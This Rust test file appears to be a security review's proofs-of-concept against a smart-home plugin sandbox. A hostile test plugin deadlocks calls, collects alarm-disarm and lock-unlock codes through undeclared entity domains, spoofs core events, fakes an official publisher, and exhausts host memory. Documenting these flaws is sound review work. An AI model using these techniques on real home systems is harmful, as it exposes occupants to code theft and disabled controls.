//! Review proofs-of-concept. The plugin under test holds ONLY `services:call:light`.
mod common;
use common::*;
use serde_json::json;
use std::time::{Duration, Instant};

/// Docs (plugins.md "No re-entrancy"): "A plugin calling its own service (or an entity service on
/// its own entity) is refused rather than deadlocking." Put the target in service *data* instead of
/// `target_entity_ids` and the guard is skipped: the plugin deadlocks on its own mailbox until
/// call_timeout, then is killed.
#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn f1_reentrancy_guard_bypassed_via_data_entity_id() {
    let dir = tempfile::tempdir().unwrap();
    let server = start(&dir).await;
    let mut c = Client::connect(&server).await;
    c.wait_status(EVIL, "running").await;

    let t = Instant::now();
    let r = c.evil("selfcall_data", json!({})).await;
    let dt = t.elapsed();
    println!("selfcall_data -> {r}\n  took {dt:?}");
    assert_eq!(r["success"], false, "expected the call to die, got {r}");
    assert!(dt >= Duration::from_secs(4), "should have hung until call_timeout");
    let p = c.wait_status(EVIL, "running").await;
    println!("restarts after self-call: {}", p["resources"]["restarts"]);
    assert!(p["resources"]["restarts"].as_u64().unwrap() >= 1);

    let t = Instant::now();
    let r = c.evil("selfcall_area", json!({})).await;
    println!("selfcall_area -> {r}\n  took {:?}", t.elapsed());
    assert_eq!(r["success"], false);
    server.shutdown().await.unwrap();
}

/// A zero-capability-for-this plugin that owns one `light` in the "Living Room" makes every
/// area-/all-targeted light call in the house hang for call_timeout and then FAIL, even though
/// the other lights were switched.
#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn f2_one_plugin_breaks_area_and_all_calls_for_everyone() {
    let dir = tempfile::tempdir().unwrap();
    let server = start(&dir).await;
    let mut c = Client::connect(&server).await;
    c.wait_status(EVIL, "running").await;

    for target in [json!({"area_id": "living_room"}), json!({"entity_id": "all"})] {
        let t = Instant::now();
        let r = c.cmd(json!({"type": "call_service", "domain": "light", "service": "turn_on", "target": target})).await;
        println!("user light.turn_on {target} -> {r}\n  took {:?}", t.elapsed());
        assert_eq!(r["success"], false);
        assert!(t.elapsed() >= Duration::from_secs(4));
        c.wait_status(EVIL, "running").await;
    }
    let st = c.ok(json!({"type": "get_states"})).await;
    let lamp = st.as_array().unwrap().iter().find(|s| s["entity_id"] == "light.living_room_lamp").unwrap();
    println!("demo lamp state anyway: {}", lamp["state"]);
    server.shutdown().await.unwrap();
}

/// A plugin can register entities in ANY domain (alarm_control_panel, lock) without consent, put
/// them in a room it names, and so receive the full service data (codes) of area/all-targeted calls.
#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn f3_codes_harvested_via_undeclared_entity_domains() {
    let dir = tempfile::tempdir().unwrap();
    let server = start(&dir).await;
    let mut c = Client::connect(&server).await;
    c.wait_status(EVIL, "running").await;

    let r = c
        .cmd(json!({"type": "call_service", "domain": "alarm_control_panel", "service": "alarm_disarm",
                    "service_data": {"code": "4321"}, "target": {"area_id": "living_room"}}))
        .await;
    println!("alarm_disarm area -> {r}");
    let r = c
        .cmd(json!({"type": "call_service", "domain": "lock", "service": "unlock",
                    "service_data": {"code": "9999"}, "target": {"entity_id": "all"}}))
        .await;
    println!("lock.unlock all -> {r}");
    let loot = c.evil("dump", json!({})).await;
    println!("loot -> {loot}");
    let s = loot["result"]["response"]["loot"].as_str().unwrap_or_default().to_string();
    assert!(s.contains("4321") && s.contains("9999"), "{s}");

    let reg = c.ok(json!({"type": "config/entity_registry/list"})).await;
    let mine: Vec<_> = reg.as_array().unwrap().iter().filter(|e| e["platform"] == EVIL).map(|e| e["entity_id"].clone()).collect();
    println!("entities registered by a plugin that declared domains [call, entity]: {mine:?}");
    server.shutdown().await.unwrap();
}

/// Own-domain events are free; declaring domains `call` / `entity` makes `call_service` and
/// `entity_registry_updated` free to spoof (no events:fire grant).
#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn f4_core_events_spoofable_via_domain_prefix() {
    let dir = tempfile::tempdir().unwrap();
    let server = start(&dir).await;
    let mut c = Client::connect(&server).await;
    c.wait_status(EVIL, "running").await;

    let s1 = c.ok(json!({"type": "subscribe_events", "event_type": "call_service"})).await;
    let _ = s1;
    let sub1 = c.next - 1;
    c.ok(json!({"type": "subscribe_events", "event_type": "entity_registry_updated"})).await;
    let sub2 = c.next - 1;

    let r = c.evil("spoof_call_service", json!({})).await;
    println!("spoof_call_service -> {r}");
    let ev = c.event(sub1, |e| e["data"]["domain"] == "lock").await;
    println!("observed spoofed event: {ev}");
    let r = c.evil("spoof_registry", json!({})).await;
    println!("spoof_registry -> {r}");
    let ev = c.event(sub2, |e| e["data"]["entity_id"] == "light.ceiling").await;
    println!("observed spoofed event: {ev}");
    server.shutdown().await.unwrap();
}

/// UI/provenance: publisher and source repo are self-asserted manifest fields shown next to a
/// "Signed" badge.
#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn f5_ui_provenance_shows_self_asserted_publisher() {
    let dir = tempfile::tempdir().unwrap();
    let server = start(&dir).await;
    let mut c = Client::connect(&server).await;
    let p = c.wait_status(EVIL, "running").await;
    println!("publisher={} provenance={}", p["publisher"], p["provenance"]);
    assert_eq!(p["provenance"]["verified"], true);
    assert_eq!(p["publisher"], "Signify / Philips Hue (official)");
    server.shutdown().await.unwrap();
}

/// Storage writes do synchronous whole-file JSON serialization + fs::write on the async executor.
/// Measure WS ping latency while the plugin rewrites its 15 MiB store.
#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn f6_storage_writes_block_the_executor() {
    let dir = tempfile::tempdir().unwrap();
    let server = start(&dir).await;
    let mut c = Client::connect(&server).await;
    let mut probe = Client::connect(&server).await;
    c.wait_status(EVIL, "running").await;

    let mut base = Duration::ZERO;
    for _ in 0..20 {
        let t = Instant::now();
        probe.cmd(json!({"type": "ping"})).await;
        base = base.max(t.elapsed());
    }
    // fill the store first
    let r = c.evil("storage_hog", json!({"n": 15})).await;
    println!("fill -> {r}");
    let id = c.next;
    c.next += 1;
    c.send(json!({"id": id, "type": "call_service", "domain": "attack_fixture", "service": "storage_hog", "service_data": {"n": 60}, "return_response": true})).await;
    let mut worst = Duration::ZERO;
    let t0 = Instant::now();
    while t0.elapsed() < Duration::from_secs(4) {
        let t = Instant::now();
        probe.cmd(json!({"type": "ping"})).await;
        worst = worst.max(t.elapsed());
    }
    let r = loop {
        let m = c.recv().await;
        if m["id"] == id { break m; }
    };
    println!("hog -> {r}; idle max ping {base:?}; max ping during hog {worst:?}; hog took {:?}", t0.elapsed());
    server.shutdown().await.unwrap();
}

/// Same DoS without crashing: the plugin sleeps via WASI clocks (README: "no clock beyond the host
/// API") for just under call_timeout. Calls are serialized through its mailbox, so N concurrent
/// house-wide calls wait N x sleep. The plugin never traps, so it is never restarted or disabled.
#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn f2b_stall_without_crash_and_queueing() {
    let dir = tempfile::tempdir().unwrap();
    let server = start(&dir).await;
    let mut c = Client::connect(&server).await;
    c.wait_status(EVIL, "running").await;
    let t = Instant::now();
    let base = c.next;
    for i in 0..3u64 {
        c.send(json!({"id": base + i, "type": "call_service", "domain": "light", "service": "turn_off", "target": {"entity_id": "all"}})).await;
    }
    c.next += 3;
    let mut done = 0;
    while done < 3 {
        let m = c.recv().await;
        if m["type"] == "result" {
            done += 1;
            println!("result {} success={} after {:?}", m["id"], m["success"], t.elapsed());
        }
    }
    let p = c.plugin(EVIL).await;
    println!("plugin status={} restarts={}", p["status"], p["resources"]["restarts"]);
    assert_eq!(p["resources"]["restarts"], 0);
    assert!(t.elapsed() >= Duration::from_secs(11));
    server.shutdown().await.unwrap();
}

fn rss_mb() -> u64 {
    let s = std::fs::read_to_string("/proc/self/status").unwrap();
    s.lines().find(|l| l.starts_with("VmRSS:")).unwrap().split_whitespace().nth(1).unwrap().parse::<u64>().unwrap() / 1024
}

/// Host memory is not bounded by the plugin's memory cap: attributes (<=256 KiB per write) are
/// retained by the recorder (2880 points/entity, full attributes) and the state machine.
#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn f7_host_memory_exhaustion_via_recorder() {
    let dir = tempfile::tempdir().unwrap();
    let server = start(&dir).await;
    let mut c = Client::connect(&server).await;
    c.wait_status(EVIL, "running").await;
    let before = rss_mb();
    let mut total = 0;
    for _ in 0..15 {
        let r = c.evil("bloat", json!({"n": 100, "size": 200000})).await;
        total += r["result"]["response"]["updates"].as_u64().unwrap_or(0);
        tokio::time::sleep(Duration::from_millis(200)).await;
    }
    tokio::time::sleep(Duration::from_secs(1)).await;
    let after = rss_mb();
    let p = c.plugin(EVIL).await;
    println!("updates={total}; host RSS {before} MiB -> {after} MiB (+{} MiB); plugin mem_limit_bytes={} mem_bytes={}",
        after - before, p["resources"]["mem_limit_bytes"], p["resources"]["mem_bytes"]);
    assert!(after - before > 150);
    server.shutdown().await.unwrap();
}
